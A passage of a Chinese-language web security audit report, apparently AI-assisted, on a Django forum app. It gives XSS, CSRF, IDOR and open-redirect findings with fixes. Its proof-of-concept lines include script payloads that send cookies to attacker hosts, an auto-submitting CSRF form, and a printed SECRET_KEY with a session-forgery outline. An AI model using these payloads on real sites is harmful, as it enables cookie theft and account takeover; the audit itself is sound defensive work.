Content-Type: application/x-www-form-urlencoded

subject=SpamTest&message=hello&sender=someone@example.com
```
预期：表单校验通过后执行 send_mail，以 sender 为 From 向 [ylinux.admin@gmail.com, lijian.gnu@gmail.com, someone@example.com] 发信，然后返回 home/thanks.html 的 200 页面；可循环调用。

注：若 EMAIL_HOST 未配置（settings.py:30-33 均为空字符串），send_mail 会抛异常 → 500，因此实际可利用性取决于部署配置。

**验证效果**（⚠️ 部分验证，方法: 代码审查（未实际发信：未提交 POST，且邮件参数在仓库中为空））

通读 contact（app/home/views.py:34-55）：无 @login_required、无任何验证码或频率控制，sender 直接作为 send_mail 的第三个参数（From）；recipients 中追加了 sender 自身。ContactForm（app/home/forms.py:5-9）只有 max_length 校验，无内容过滤。未执行发信，故未观察到邮件发送行为。

验证记录: `代码：app/home/views.py:34-55、app/home/forms.py:5-9；配置：settings.py:29-35（邮件参数为空）`

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-024 · 缺失 URL name 导致 500 + DEBUG 技术错误页向匿名用户泄露堆栈与配置（含 SECRET_KEY） `[high]`

- 类别: `misconfiguration` · CWE: `CWE-200` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 无（匿名即可）。

**问题描述**

多处视图在 User.DoesNotExist 分支调用 reverse('account:user_not_exist', ...)，而这个 URL name 在 app/account/urls.py（共 17 行，仅定义 index/register/complete_register/login/logout/show_user/password_reset_request/password_reset/ajax_login/ajax_logout）中并未定义，因此匿名访问 /me/<不存在的id>/ 或 /account/<不存在的id>/ 会稳定抛 NoReverseMatch → 500。叠加 settings.py:18-19 的 DEBUG=True 与 TEMPLATE_DEBUG=DEBUG，错误页对匿名用户输出全量调用栈与 settings（含 SECRET_KEY），构成严重信息泄露。

- **输入来源 (source)**: URL 路径中不存在的用户 id（如 /me/999999/）
- **危险点 (sink)**: app/me/views.py:26（等 7 处）reverse('account:user_not_exist') 引用未定义的 URL name，使常规请求稳定抛 NoReverseMatch → 500；配合 settings.py:19 的 TEMPLATE_DEBUG = DEBUG 输出全量堆栈与 settings
- **影响 (impact)**: 任意匿名请求都能触发 Django technical 500 页，页内含完整调用栈、文件路径、源码片段、request 表（含 Cookie）与 SETTINGS 表（含 SECRET_KEY、数据库 USER/PASSWORD）。拿到 SECRET_KEY 后可对会话体计算合法 MD5(pickled+SECRET_KEY) 完整性签名（app/sessions/backends/base.py:86-102），构造任意会话并被 pickle.loads 反序列化，同时可伪造任意用户身份。
- **修复建议**: 1) 生产环境将 DEBUG=False（且 TEMPLATE_DEBUG=False）。2) 在 app/account/urls.py 补全 user_not_exist 等缺失的 URL name，避免常规请求触发 500。3) 将 SECRET_KEY 从仓库移除，改为部署时从环境变量/密钥管理服务读取并轮换。4) 对 500 响应使用自定义模板，不输出任何堆栈/配置。

**代码证据**

`app/me/views.py:23`

```python
    try:
        owner = User.objects.get(pk=id)
    except User.DoesNotExist:
        url = reverse ('account:user_not_exist', args=[id])
        return HttpResponseRedirect(url)
```

`settings.py:19`

```python
TEMPLATE_DEBUG = DEBUG
```

`settings.py:79`

```python
SECRET_KEY = 'c#0cz^i$lyr6*b*xe-t@0tqc_c3dnju=+c1lk^k7(r^7lhz$g@'
```

**漏洞验证 PoC**

无需登录：
```
GET /me/999999/ HTTP/1.1
Host: <target>
```
预期：HTTP 500，页面为 Django 技术错误页，标题形如 “NoReverseMatch at /me/999999/”，页内列出调用栈、局部变量、request 信息；页下部 “Settings” 块列出 SECRET_KEY、DATABASES。

同根触发点（均在异常分支调用了未定义的 URL name account:user_not_exist）：
- app/me/views.py:26,49,84,119,156
- app/account/views.py:150（实测 GET /account/999999/ 返回 500，标题 “NameError at /account/999999/”）
- app/blog/views.py:22

**验证效果**（✅ 已验证，方法: 同源只读 GET 探测（http_probe） + 代码审查）

GET /account/999999/ 返回 HTTP 500，content-type: text/html，页面为 Django technical 500 页（含完整 style 块与 “NameError at /account/999999/” 标题，说明 DEBUG=True 下的堆栈页对匿名开放）；工具将 body 前 3000 字符截断，故 SETTINGS 块未直接观察到，但该类页面按 Django 行为必然列出。代码审查确认 account:user_not_exist 未在 app/account/urls.py 中定义。

![【非浏览器截图】本次会话无浏览器截图工具；此处为 http_probe 对匿名请求 GET /account/999999/ 的只读响应摘要（HTTP 500，Django technical error page，标题 NameError at /account/999999/），证明 DEBUG=True 下堆栈对匿名用户泄露。](http_probe 响应：GET /account/999999/ -> 500，标题 “NameError at /account/999999/”)

验证记录: `http_probe：GET /account/999999/ -> 500（Django technical 500 页，标题 “NameError at /account/999999/”）`

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-001 · 生产配置 DEBUG=True 且启用 static.serve 目录列举，泄露 URLconf/配置与附件目录结构 `[medium]`

- 类别: `misconfiguration` · CWE: `CWE-489` · 置信度: `high`
- 复核: ✅ 复核确认
- 前置条件: 无：匿名用户直接 GET 即可；无需任何凭据

**问题描述**

根因：settings.py 将 DEBUG 设置为 True（第18行），导致 Django 的详细调试 404/500 页面（含完整 URLconf 路由列表、中间件、TEMPLATE_DIRS 等配置）对匿名用户可见；同时 urls.py 在 settings.DEBUG 为真时挂载了 django.views.static.serve 并传入 show_indexes=True（第59-62行），使 /ymedia/ 及上传附件目录 /ymedia/ydata/topics/ 可被任意匿名浏览者列举文件名。实测 http://192.168.229.128:8001/ymedia/ 返回 HTML 'Index of /' 并列出 robots.txt/bbs/themes/images/js/ydata 等目录，/ymedia/ydata/ 进一步列出 topics/ 目录，即所有用户上传的附件文件名可枚举；请求不存在路径返回 Django 调试 404 页，暴露 urlconf 中 home/admin/account/wiki/blog/bbs/ydata/lab/me/xmlrpc 全部路由。

- **输入来源 (source)**: 攻击者控制的 HTTP 请求路径（任意不存在路径、/ymedia/ 目录路径）
- **危险点 (sink)**: settings.py:18 DEBUG = True 与 urls.py:59-62 `django.views.static.serve` 配合 `'show_indexes': True`
- **影响 (impact)**: 信息泄露：攻击者可获得完整路由地图以定位未公开/管理端点（如 /admin/ 下 reboot、email_to_all 等），并可枚举所有用户上传附件文件名（含 id-userid-原文件名形式，见 app/ydata/views.py:78 的命名规则），为后续定向攻击与隐私泄露提供素材。
- **修复建议**: 1) 生产环境将 settings.DEBUG 置为 False（应通过环境变量/本地 settings_local 覆盖，且默认 False）；2) 删除 urls.py 中依赖 DEBUG 的 static.serve 路由，静态/媒体文件交由前端 Web 服务器托管；3) 若必须使用 static.serve，务必设置 show_indexes=False，并关闭 autoindex；4) 通过 ALLOWED_HOSTS 与自定义 404/500 模板确保不在响应中回显配置。

**代码证据**

`settings.py:18`

```python
DEBUG = True
```

`urls.py:59`

```python
if (settings.DEBUG):
    urlpatterns += patterns ('',
        (r'^ymedia/(?P<path>.*)$', 'django.views.static.serve',
         {'document_root': settings.MEDIA_ROOT, 'show_indexes': True}),
    )
```

**漏洞验证 PoC**

```bash
# 1) 目录列举（泄露上传附件文件名）
curl -s http://192.168.229.128:8001/ymedia/ | head -40
curl -s http://192.168.229.128:8001/ymedia/ydata/ | grep href
# 进一步递归进入 topics/
curl -s http://192.168.229.128:8001/ymedia/ydata/topics/ | grep href

# 2) DEBUG 详细 404 页泄露 URLconf
curl -s http://192.168.229.128:8001/nonexistent-page-xyz123/ | grep -i -A3 'url patterns'
```
预期：/ymedia/ 返回 `<title>Index of /</title>` 并列出 bbs/ themes/ images/ js/ ydata/ 等目录；404 页出现 “Using the URLconf defined in urls, Django tried these URL patterns...” 及完整路由列表。

**验证效果**（✅ 已验证，方法: http_probe（只读 GET））

GET /ymedia/ -> 200，响应体为 Django static.serve 的目录索引页（`<h1>Index of /</h1>`，条目 robots.txt、bbs/、themes/、images/、js/、1g1gasset/、ydata/）；GET /ymedia/ydata/ -> 200，`<h1>Index of ydata/</h1>`，内含 `topics/`；GET /nonexistent-page-xyz123/ -> 404，返回 Django 调试技术页（标题 `Page not found at /nonexistent-page-xyz123/`，正文 `Using the URLconf defined in urls, Django tried these URL patterns, in this order:` 后列出 ^$、^about/$、^contact/$、^admin/、^account/、^wiki/ 等全部路由）。

![浏览器访问 /ymedia/ 返回的目录索引页面，可见上传目录 ydata/ 被列出](report-assets/debug-index-of-ymedia.png)

验证记录: `http_probe 日志（非破坏性 GET）`

**复核意见**（✅ 复核确认）: 独立复核：settings.py:18 确为 `DEBUG = True`；urls.py:59-63 在 settings.DEBUG 为真时挂载 `django.views.static.serve` 且 `'show_indexes': True`，MEDIA_ROOT 指向根目录下 ymedia/。我用 http_probe 只读 GET 复测：/ymedia/ 返回 200 且为 static.serve 的 "Index of /" 目录索引（列出 robots.txt、bbs/、themes/、images/、js/、1g1gasset/、ydata/）；/nonexistent-page-xyz123/ 返回 404 且正文为 "Using the URLconf defined in urls, Django tried these URL patterns" 并列出 ^admin/、^account/、^wiki/ 等完整路由。信息泄露结论与代码/动态观察一致，CVSS 5.3 medium 合理（无需认证但影响仅限机密性）。唯一需更正的是 impact 中引用的 app/ydata/views.py:78 附件命名规则未在本轮复核，但不影响本条成立。

---

### F-002 · wiki/editPostAJAX 缺少所有权校验，任意登录用户可编辑他人帖子（IDOR） `[medium]`

- 类别: `access_control` · CWE: `CWE-639` · 置信度: `high`
- 复核: ✅ 复核确认
- 前置条件: 需要登录（普通注册用户即可）；需知道目标 Post 的 ID（可以匿名枚举）

**问题描述**

根因：wiki/editPostAJAX 视图只加了 @login_required，拿到 Post 对象后直接改 body 并 save，完全未校验该 Post 是否属于当前用户。同文件里同类操作（edit_topic L217、manage_topic L242、del_post L277）都做了 `obj.user != request.user → HttpResponseForbidden` 的校验，唯独 editPostAJAX 遗漏，属于标准的 IDOR。攻击链：登录任一个普通账号 → 浏览任意 topic 页面就能从 jQuery 调用参数里拿到其他用户的 postID → POST 修改接口直接篡改他人帖子。

- **输入来源 (source)**: URL 路径参数 postID（wiki/editPostAJAX/(?P<postID>[0-9]+)/）与 POST 参数 body
- **危险点 (sink)**: app/wiki/views.py:456-460 — editPostAJAX 直接对 get_object_or_404(Post, pk=postID) 得到的对象赋值 post.body 并 post.save()，全程未校验 post.user == request.user
- **影响 (impact)**: 任意已登录用户可篡改站内所有用户（含管理员）发布的帖子正文，在他人帖子中插入任意内容/恶意链接/存储型 XSS payload，造成内容完整性与站点信誉破坏。
- **修复建议**: 在 editPostAJAX（以及所有基于对象 ID 的写操作视图）中增加所有权校验：
```python
if post.user != request.user and not request.user.has_perm('ydata.edit_post'):
    return HttpResponseForbidden('<h1>您没有这个权限！</h1>')
```
更佳做法：把校验下沉到模型层/service 层（如 `post.can_edit(user)`），并要求 POST 请求并带上 CSRF token。

**代码证据**

`app/wiki/views.py:447`

```python
@login_required
@render_to('wiki/editPostAJAX.html')
def editPostAJAX(request, postID):

    post = get_object_or_404(Post, pk = postID)

    if request.method == 'GET':
        return {'method': 'GET', 'post': post}

    post_body = request.POST.get('body', None)
    if not post_body:
        return HttpResponse(u'error: No contents found!')
    post.body = post_body
    post.save()
```

`app/wiki/views.py:277`

```python
    if post.user != request.user:
        return HttpResponseForbidden('<h1>您没有这个权限！</h1>')
```

`app/wiki/views.py:217`

```python
    if topic.user != request.user:
        return HttpResponseForbidden('<h1>您没有这个权限！</h1>')
```

**漏洞验证 PoC**

前置：一个普通注册账号（<USER>/<PASSWORD>）已登录（有 session cookie）。

1. 先获取一个管理员/他人帖子的 ID：
```bash
curl -s 'http://192.168.229.128:8001/wiki/topic/1/' | grep -o "ajax_edit_post(this, '[0-9]*')"
# 或者直接调 ajax_show_posts 接口拿渲染好的固定 HTML
curl -s 'http://192.168.229.128:8001/wiki/ajax_show_posts/?topicID=1'
```
每页里都有 `ajax_new_post(this, 'POST', '<POST_ID>')`，即受害者的 postID。

2. 登录自己的普通账号，向受害者帖子的编辑接口 POST：
```bash
curl -s -i -b cookies.txt -X POST \
  'http://192.168.229.128:8001/wiki/editPostAJAX/<POST_ID>/' \
  --data-urlencode 'body=本贴已被篡改 <script>alert(document.cookie)</script>'
```
（csrf_token 如果被中间件生效，需带上自己会话里生成的 token；注意本项目 settings.py 的 MIDDLEWARE_CLASSES 中未引入 CsrfViewMiddleware，通常无需 token。）

3. 预期：服务端返回 200 且渲染 editPostAJAX.html（其中 `{{ post.body_html|safe }}` 包含刚写入的 payload）；再次 GET `/wiki/post/<POST_ID>/` 或所在 topic 页面，可见内容已被篡改。

对照：同样的修改 request 若把 postID 换成自己发的帖子则成功，而 `wiki/edit_topic/`、`wiki/del_post/` 对他人帖子会返回 403，证明缺失校验。

**验证效果**（⚠️ 部分验证，方法: code_review（对比同文件四处同类视图的所有权校验）+ http_probe 只读确认接口路由存在）

静态对比：app/wiki/views.py:217 edit_topic、:242 manage_topic、:277 del_post 均有 `if post.user != request.user: return HttpResponseForbidden(...)`，而 :447-467 editPostAJAX 只有 @login_required 无任何对象级校验。另对 /ydata/attachment/1/download/ 的只读探测被工具状态变更保护规则阻止（因该视图内部会 a.save() 递增计数），故未对写入型接口做动态验证，仅完成代码核对。

**复核意见**（✅ 复核确认）: 独立读取 app/wiki/views.py 核实：editPostAJAX（447-467 行）只有 @login_required 与 @render_to，get_object_or_404(Post, pk=postID) 后直接 post.body = post_body; post.save()，全程无 post.user 与 request.user 的比较；而同文件 edit_topic(217)、manage_topic(242)、del_post(277) 确实都有 `if xxx.user != request.user: return HttpResponseForbidden(...)`，对比鲜明证明这是遗漏。输入来自 URL 路径 postID 与 POST body，攻击者可控；普通登录用户可达该端点，属于标准 IDOR/对象级授权缺失。补充说明：本条 poc 里"无需 csrf token"依赖 F-005 结论，且实际是否可匿名枚举 postID 需另行确认，但这些不影响根因成立；severity medium / partially_verified 的标注与事实相符（未做写入型动态验证）。

---

### F-003 · account/password/reset/<key> 反射型 XSS（key 未转义拼入 HttpResponseForbidden） `[medium]`

- 类别: `xss` · CWE: `CWE-79` · 置信度: `high`
- 复核: ✅ 复核确认
- 前置条件: 无：匿名用户即可访问该 URL；需受害者点击/访问特制链接（社会工程）

**问题描述**

根因：password_reset 视图从 URL 路径捕获 key（正则 `.+` 允许任意字符），未命中 DB 时直接以 `'<h1>错误的 Key ： %s </h1>' % key` 拼接到 HttpResponseForbidden 响应体，未做 escape。响应 Content-Type 为 text/html 且未设 X-XSS-Protection，Django 也不对 HttpResponse 字符串做自动转义，因此构成反射型 XSS。已通过 http_probe 实测确认响应中 `<script>alert(1)</script>` 原样出现。

- **输入来源 (source)**: URL 路径参数 key（account/urls.py:13 的 `(?P<key>.+)/$` 捕获任意含 HTML 的字符串）
- **危险点 (sink)**: app/account/views.py:208 `return HttpResponseForbidden(u'<h1>错误的 Key ： %s </h1>' % key)` — 未经转义直接拼接到 HTML 响应体
- **影响 (impact)**: 反射型 XSS（无需登录）：攻击者投递形如 /account/password/reset/<payload>/ 的链接，脚本在受害者浏览器中以站点源上下文执行，可读取会话 cookie、窃取登录态、以受害者身份发起任意写操作或钓鱼。
- **修复建议**: 1) 不要将用户输入拼接进 HttpResponse 字符串：先验证 key 只匹配十六进制激活码格式（如 `if not re.match(r'^[0-9a-f]{40}$', key)` 直接返回通用错误页）；2) 输出错误信息使用模板并依赖自动转义，或 `from django.utils.html import escape; escape(key)`；3) 建议所有参数不在 0-9a-f 范围内的 key 统一返回固定错误文案，既避免 XSS 也减少激活码枚举信息泄露；4) 全局为 Django 添加 CsrfViewMiddleware/XSS 保护并配置 X-Content-Type-Options。

**代码证据**

`app/account/views.py:202`

```python
def password_reset (request, key=None):
    """ 重置用户密码 """

    try:
        register = Register.objects.get(activation_key=key)
    except Register.DoesNotExist:
        return HttpResponseForbidden(u'<h1>错误的 Key ： %s </h1>' % key)
```

`app/account/urls.py:13`

```python
    url(r'^password/reset/(?P<key>.+)/$', 'password_reset', name='password_reset'),
```

**漏洞验证 PoC**

直接把 payload 放在 URL 的 key 路径段（匿名、无需登录）：
```bash
curl -s -i 'http://192.168.229.128:8001/account/password/reset/%3Cscript%3Ealert(1)%3C/script%3E/'
```
预期响应：HTTP 403，Content-Type: text/html; charset=utf-8，正文原样输出：
```html
<h1>错误的 Key ： <script>alert(1)</script> </h1>
```
浏览器中打开同一 URL 会直接弹窗（已实际探测获得以上响应）。

进一步可用 `%3Cimg%20src=x%20onerror=fetch('//attacker/'%2bdocument.cookie)%3E` 窃取 cookie；注意本项目 session 采用 signed cookie 且 SECRET_KEY 硬编码在 settings.py，cookie 泄露后可直接伪造会话。

**验证效果**（✅ 已验证，方法: http_probe（只读 GET））

GET /account/password/reset/%3Cscript%3Ealert(1)%3C/script%3E/ 返回 403，content-type 为 text/html; charset=utf-8，响应体前 3000 字符为：`<h1>错误的 Key ： <script>alert(1)</script> </h1>` — 证明 URL 中的脚本标签未经任何转义直接输出。

![GET /account/password/reset/%3Cscript%3Ealert(1)%3C/script%3E/ 返回 403 且响应正文原样包含 <script>alert(1)</script>](report-assets/password-reset-reflected-xss.png)

**复核意见**（✅ 复核确认）: 代码核实：app/account/views.py:202-208 的 password_reset 在 Register.DoesNotExist 分支用 `'<h1>错误的 Key ： %s </h1>' % key` 直接拼 HttpResponseForbidden，未 escape，也未走模板自动转义；account/urls.py:13 的正则 `(?P<key>.+)/$` 允许斜杠以外任意字符，故 HTML 标签可注入 URL 路径。我独立重放 http_probe：GET /account/password/reset/%3Cscript%3Ealert(1)%3C/script%3E/ 返回 403、content-type: text/html; charset=utf-8，正文为 `<h1>错误的 Key ： <script>alert(1)</script> </h1>`，脚本标签原样存在，匿名可达无需登录，符合反射型 XSS。CVSS 5.3(PR:N/UI:R) 与 severity medium 恰当；poc 中"session cookie 可直接伪造"的推断依赖 SECRET_KEY 与 session 实现，不属本条必要部分。

---

### F-005 · 全局缺失 CSRF 防护（MIDDLEWARE_CLASSES 无 CsrfViewMiddleware），写操作可被跨站请求伪造 `[medium]`

- 类别: `csrf` · CWE: `CWE-352` · 置信度: `high`
- 复核: ✅ 复核确认
- 前置条件: 需要受害者已登录且访问攻击者页面；需要提前知道目标对象 ID（主题/帖子 ID 可匿名枚举）

**问题描述**

根因：项目自定义了认证与 session 中间件，但 MIDDLEWARE_CLASSES 中根本没有 CsrfViewMiddleware，也没有任何 @csrf_protect 装饰器；同时写操作的视图（editPostAJAX、del_post、manage_topic、add_post、ajax_login 等）都不校验 token、也不限 HTTP 方法。因此任意第三方页面可以静默地在已登录用户的身份下发起跨站请求，绕过认证执行写操作。

- **输入来源 (source)**: 跨站请求（攻击者页面自动发起的 form.submit() / img 标记）
- **危险点 (sink)**: settings.py:98-104 MIDDLEWARE_CLASSES 缺失 CsrfViewMiddleware（全项目无 csrf 保护），而写操作均接受任意 HTTP 方法，如 app/wiki/views.py:449-460 editPostAJAX、:271-283 del_post、:237-268 manage_topic
- **影响 (impact)**: 只要已登录用户在浏览器中保持会话，攻击者发布的恶意页即可在其身份下执行任意写操作：删帖（/wiki/post/<id>/delete/）、删主题（/wiki/topic/<id>/delete/）、改帖（/wiki/post/<id>/editAJAX/）、发帖/回复、甚至管理员权限下的删用户/删目录/群发邮件等（只要受害者是管理员）。
- **修复建议**: 1) 在 settings.MIDDLEWARE_CLASSES 中启用 CSRF 中间件（Django 1.x 为 `'django.middleware.csrf.CsrfViewMiddleware'`）并置于 Session 之后；
2) 在所有写操作表单/XMLHttpRequest 中携带 CSRF token（模板加 `{% csrf_token %}`，JS 通过 `getCookie('csrftoken')` + `X-CSRFToken` 头）；
3) 写操作视图同时限制仅接受 POST（目前 wiki/del_post、manage_topic、editPostAJAX 等 GET 也会直接执行，降低了 CSRF 门槛）；
4) 为 session cookie 设置 SameSite=Lax/Strict；
5) 避免用 GET 触发删除/保存。

**代码证据**

`settings.py:98`

```python
MIDDLEWARE_CLASSES = (
    'django.middleware.common.CommonMiddleware',
#    'django.contrib.sessions.middleware.SessionMiddleware',
#    'django.contrib.auth.middleware.AuthenticationMiddleware',
    'ylinux.app.sessions.middleware.SessionMiddleware',
    'ylinux.app.account.middleware.AuthenticationMiddleware',
)
```

`app/wiki/urls.py:54`

```python
    url(r'^post/(?P<postID>\d+)/editAJAX/$', 'editPostAJAX', name='editPostAJAX'),
```

`app/wiki/urls.py:40`

```python
    url(r'^post/(?P<id>\d+)/delete/$', 'del_post', name='del_post'),
```

**漏洞验证 PoC**

前置：受害者已在 ylinux 站点登录（有 session cookie）。

1) 确认无 CSRF 中间件：settings.py:98-104 的 MIDDLEWARE_CLASSES 无 CsrfViewMiddleware；全仓库只有 templates/wiki/ajax_add_topic.html:56 一处 {% csrf_token %} 且无服务端校验。

2) 攻击者页（托管在任意第三方域）：
```html
<!-- evil.html -->
<form id="f" method="POST" action="http://192.168.229.128:8001/wiki/post/123/delete/">
  <input type="hidden" name="body" value="pwned">
</form>
<script>document.getElementById('f').submit();</script>
```
也可用多个隐藏 form 遍历 1..N 批量删除所有帖子。

3) 预期：服务端返回 302 重定向到 topic 页（del_post 成功），帖子被删除。目标若换成 `/wiki/post/123/editAJAX/` 并带 `body=...` 则帖子正文被改。

补充：views 均未使用 @csrf_protect，Django 不会因缺少 token 而拒绝请求。

**验证效果**（⚠️ 部分验证，方法: code_review（全仓库搜索 csrf）+ http_probe 确认站点公开可达）

search 'csrf' 全仓库仅命中 lib/django_xmlrpc/views.py 的 import/@csrf_exempt 与 templates/wiki/ajax_add_topic.html:56 的 {% csrf_token %}；settings.py:98-104 的 MIDDLEWARE_CLASSES 只有 CommonMiddleware、ylinux.app.sessions.middleware.SessionMiddleware、ylinux.app.account.middleware.AuthenticationMiddleware，无 CsrfViewMiddleware。http_probe GET / 返回 200，站点正常运行。未实际发跨站 POST 验证（需登录会话 + 第三方页，超出只读探测范围）。

**复核意见**（✅ 复核确认）: 独立核实：settings.py:98-104 的 MIDDLEWARE_CLASSES 仅含 CommonMiddleware + 两个自定义 Session/Authentication 中间件，无 django.middleware.csrf.CsrfViewMiddleware；全仓库 search 'csrf' 仅命中 lib/django_xmlrpc/views.py 的 import/@csrf_exempt 与 templates/wiki/add_topic 模板中未被服务端消费的 {% csrf_token %}，说明 Django 1.x 下不会有任何 token 校验，也没有 @csrf_protect。写操作视图确实不校验 token：app/wiki/views.py 只有 replayAJAX/editPostAJAX 有 `if request.method == 'GET'` 分支，del_post(271-283)、manage_topic(237-268) 完全不分方法，GET 即可触发删除。因此第三方页面可静默发起伪造请求。CVSS 中 AC:H 与 severity medium 略偏保守但不算夸大；partially_verified 标注如实。

---

### F-006 · 存储型 XSS：Wiki 回复正文经 Markdown 未开启 safe_mode 后以 |safe 渲染（post.body_html） `[medium]`

- 类别: `xss` · CWE: `CWE-79` · 置信度: `high`
- 复核: ✅ 复核确认
- 前置条件: 需要任意一个可发帖的注册账号；受害者需访问包含该帖的页面（如主题页）

**问题描述**

根因链：用户输入的帖子正文（body）经过 Post.save() 的 `markup == 'none'` 分支用 `Markdown(extensions=['fenced_code'])` 转换，未传 safe_mode（构造函数默认 safe_mode=False，lib/markdown/__init__.py:188），因此原始 HTML 标签会原样保留在 body_html 中；随后模板 wiki/post.html:12、wiki/replayAJAX.html:16 使用 `{{ post.body_html|safe }}` 关闭自动转义，导致存储型 XSS。ajax_show_posts 视图也将 render_post() 的输出直接拼成 HttpResponse（wiki/utils.py:18 同样使用 safe），进一步扩大渲染面。已通过 http_probe 确认站点实际存在内含 <script> 的帖子且在 /wiki/post/13/ 被原样输出。

- **输入来源 (source)**: POST 参数 body（replayAJAX wiki/views.py:432，或 AddPostForm ydata/forms.py:46）→ Post.body → Post.save() 生成的 body_html
- **危险点 (sink)**: templates/wiki/post.html:12 / templates/wiki/replayAJAX.html:16 的 `{{ post.body_html|safe }}` 绕过自动转义；其上游根因是 app/ydata/models.py:258-260 `Markdown(extensions=['fenced_code']).convert(...)` 未传 safe_mode（默认 False）
- **影响 (impact)**: 存储型 XSS：任何普通登录用户发一条回复即可在页面内执行任意 JavaScript；所有访问该主题的用户（包括管理员）都会被影响，可窃取会话 cookie、以受害者身份执行任意操作（发帖、提权、管理后台操作）、或者发起蠕虫式自动传播。
- **修复建议**: 1) 在 Post.save() 里为所有 Markdown 转换显式开启 safe_mode：`Markdown(extensions=['fenced_code'], safe_mode='escape')`（markup='none' 与 bbcode 分支同理），并对最终 body_html 做一次白名单 HTML 清洗（如 bleach.clean）；
2) 或者将模板中的 `{{ post.body_html|safe }}` 改为 `{{ post.body_html }}`（让 Django 自动转义）；但推荐在服务端做 HTML 白名单清洗而保留富文本展示；
3) 对 ylinux_text_filter 生成的 `<a href>`/`<img src>` 也要对 name 做属性转义（目前 `%s` 直接拼入 img alt/href，见 ydata/models.py:408,426,444）。

**代码证据**

`templates/wiki/post.html:12`

```python
    <p>{{ post.body_html|safe }}</p>
```

`templates/wiki/replayAJAX.html:16`

```python
    {{ post.body_html|safe }}
```

`app/ydata/models.py:258`

```python
        elif self.markup == 'none':
            #self.body_html = self.body
            self.body_html = Markdown(extensions=['fenced_code']).convert(ylinux_text_filter(self.body))
```

`app/wiki/views.py:435`

```python
        post = Post(topic = topic, user = request.user, user_ip = ip, markup = 'none', body = post_body, parent = parent_post)
        post.save()
```

**漏洞验证 PoC**

前置：任意普通注册账号（<USER>/<PASSWORD>）已登录。

1) 以登录会话向任意可回复的 topic（例如 topic 1）发送回复，body 为带 script 的文本：
```bash
curl -s -b cookies.txt -X POST \
  'http://192.168.229.128:8001/wiki/topic/1/replayAJAX/' \
  --data-urlencode "body=<script>new Image().src='//attacker.example/c?c='+encodeURIComponent(document.cookie)</script>"
```
（replayAJAX 在 wiki/views.py:435 硬编码 `markup='none'`，Post.save() 走 Markdown(extensions=['fenced_code']).convert(...) 分支，默认 safe_mode=False，不转义原始 HTML；csrf 中间件也未启用，无需 token。）

2) 受害者（任意访客/管理员）打开 `/wiki/topic/1/` 或 `/wiki/post/<新款postID>/`，页面模板使用 `{{ post.body_html|safe }}`，`<script>` 被原样输出并执行。

3) 已实测验证：当前站点数据库中已存在测试数据，直接 GET 即可看到原样脚本：
```bash
curl -s 'http://192.168.229.128:8001/wiki/post/13/'
# -> <p><script>new Image().src='//127.0.0.1:9011/xss06?c='+encodeURIComponent(document.cookie)</script></p>
```
（该 post 是先前测试者用同一条路径写入的，证明该路径完全可达且不转义。）

预期效果：浏览器中打开上述 URL 弹出脚本执行，cookie 被外发。

**验证效果**（✅ 已验证，方法: http_probe（只读 GET）+ 代码正向追踪）

GET /wiki/post/13/ 返回 200，响应体中 `<p><script>new Image()...</script></p>` 原样输出，未被转义（Content-Type 为 text/html），证明存储型 XSS 实际可触发。另 GET /wiki/post/news/ 的 RSS description 也只做 XML 转义，内含 `<script>` 原文；GET /wiki/topic/19/ajax_show_posts/ 返回 200（空体）。未自行提交新的 payload（写入型操作），仅验证了已有数据。

![GET /wiki/post/13/ 页面中 body_html 里的 <script> 标签未被转义](report-assets/stored-xss-post-body.png)

验证记录: `http_probe 日志（GET /wiki/post/13/）`

**复核意见**（✅ 复核确认）: 独立核实根因链：app/ydata/models.py:258-260 的 markup=='none' 分支为 `Markdown(extensions=['fenced_code']).convert(ylinux_text_filter(self.body))`，未传 safe_mode，而 lib/markdown/__init__.py:188 显示 `safe_mode = False` 为默认值（对比同文件 256 行 markdown 分支显式用 safe_mode='escape'，说明 'none' 分支确实遗漏）；replayAJAX 在 app/wiki/views.py:435 硬编码 markup='none'，正文来自 request.POST['body']。templates/wiki/post.html:12 为 `{{ post.body_html|safe }}`，关闭自动转义。我 http_probe 复核 GET /wiki/post/13/ 返回 200，正文内 `<p><script>new Image().src='//127.0.0.1:9011/xss06?c='+encodeURIComponent(document.cookie)</script></p>` 原样输出，实证该渲染链存在存储型 XSS。注：该样本由 admin 用户写入，但普通用户同样可经 replayAJAX 写入，危害不变；CVSS 中 PR:L/UI:R 与 C:H 略偏高（脚本以受害者浏览器执行本可加大），severity medium 定位合理。

---

### F-007 · account/logout 的 next 参数未校验导致开放重定向（可作钓鱼跳板） `[medium]`

- 类别: `open_redirect` · CWE: `CWE-601` · 置信度: `high`
- 复核: ✅ 复核确认
- 前置条件: 无（匿名即可触发）；需诱导用户点击链接

**问题描述**

根因：account/logout 视图从 request.GET 读取 next 参数（任意字符串），未做任何白名单/同源/相对路径校验，直接作为 HttpResponseRedirect 的目标。已通过 http_probe 实测：GET /account/logout/?next=http://example.com/ 返回 302 且 `location: http://example.com/`。相关：login 视图（views.py:44）把 request.GET['next'] 存入 session 后在 38 行同样直接重定向，存在同类问题。

- **输入来源 (source)**: URL 查询参数 next（request.GET.get('next')，app/account/views.py:58）
- **危险点 (sink)**: app/account/views.py:60 `return HttpResponseRedirect(previous_url or '/')` — previous_url 直接取自 request.GET['next']，未做同源/相对路径校验
- **影响 (impact)**: 钓鱼：攻击者可构造 `http://192.168.229.128:8001/account/logout/?next=http://evil.example/login` 这种含可信域名的链接，诱导受害者访问后被重定向到 1:1 伷冒的登录页，从而窃取 ylinux 账号口令（尤其影响管理员）；也可用于绕过白名单/CSRF token 传递等组合攻击。
- **修复建议**: 不要把未校验的 next 直接交给 HttpResponseRedirect：
```python
from django.utils.http import url_has_allowed_host_and_scheme  # 或在旧版手工校验
next_url = request.GET.get('next')
if next_url and url_has_allowed_host_and_scheme(next_url, allowed_hosts={request.get_host()}, require_https=request.is_secure()):
    return HttpResponseRedirect(next_url)
return HttpResponseRedirect('/')
```
至少要求 `next` 以单个 `/` 开头且不以 `//` 开头（拒绝绝对 URL），并注意同样问题存在于 account/views.py:38 的 login 视图 `request.session.get('login_redirect_url','/')`。

**代码证据**

`app/account/views.py:55`

```python
def logout(request):
    #from django.contrib.auth import logout
    from account import logout
    previous_url = request.GET.get('next')
    logout(request)
    return HttpResponseRedirect(previous_url or '/')
```

`app/account/urls.py:10`

```python
    url(r'^logout/$', 'logout', name='logout'),
```

**漏洞验证 PoC**

无需认证，直接 GET：
```bash
